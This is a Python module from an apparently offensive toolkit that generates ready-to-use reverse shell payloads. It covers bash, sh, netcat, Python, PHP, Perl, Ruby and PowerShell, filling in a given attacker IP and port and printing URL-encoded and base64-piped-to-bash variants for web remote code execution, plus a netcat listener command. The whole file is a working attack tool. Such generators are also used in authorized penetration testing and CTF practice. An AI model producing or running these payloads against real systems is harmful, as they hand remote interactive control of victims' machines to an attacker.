"""
payloads.py — generate ready reverse shells / payloads with YOUR ip+port filled,
plus URL-encoded and base64 variants for web RCE. (v3)

Usage:
    python3 run.py payload <kind> <lhost> [lport]
    python3 run.py payload all 10.8.1.5 4444
kinds: bash sh nc nc-mkfifo python php perl ruby powershell all
"""
from __future__ import annotations

import base64
from urllib.parse import quote

from . import ui

SHELLS = {
    "bash": "bash -c 'bash -i >& /dev/tcp/{ip}/{port} 0>&1'",
    "sh": "sh -i >& /dev/tcp/{ip}/{port} 0>&1",
    "nc": "nc {ip} {port} -e /bin/bash",
    "nc-mkfifo": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f",
    "python": "python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"{ip}\",{port}));"
              "[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn(\"/bin/bash\")'",
    "php": "php -r '$s=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "perl": "perl -e 'use Socket;$i=\"{ip}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname"
            "(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");"
            "open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}}'",
    "ruby": "ruby -rsocket -e'f=TCPSocket.open(\"{ip}\",{port}).to_i;exec sprintf("
            "\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
    "powershell": "powershell -NoP -c \"$c=New-Object System.Net.Sockets.TCPClient('{ip}',{port});"
                  "$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length))"
                  "-ne 0){{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|"
                  "Out-String);$s.Write(([text.encoding]::ASCII).GetBytes($r),0,$r.Length)}}\"",
}


def gen(kind, ip, port):
    raw = SHELLS[kind].format(ip=ip, port=port)
    return raw


def run(args):
    if len(args) < 2:
        print("usage: python3 run.py payload <kind> <lhost> [lport]")
        print("kinds:", ", ".join(SHELLS), "all")
        return
    kind, ip = args[0], args[1]
    port = args[2] if len(args) > 2 else "4444"
    print(ui.dim(f"# listener:  nc -lvnp {port}\n"))
    kinds = list(SHELLS) if kind == "all" else [kind]
    for k in kinds:
        if k not in SHELLS:
            print(ui.yellow(f"unknown kind '{k}'. kinds: {', '.join(SHELLS)}, all"))
            continue
        raw = gen(k, ip, port)
        print(ui.cyan(f"[{k}]"))
        print("  raw:  " + raw)
        print(ui.dim("  url:  " + quote(raw)))
        b64 = base64.b64encode(raw.encode()).decode()
        print(ui.dim(f"  b64:  echo {b64}|base64 -d|bash"))
        print()
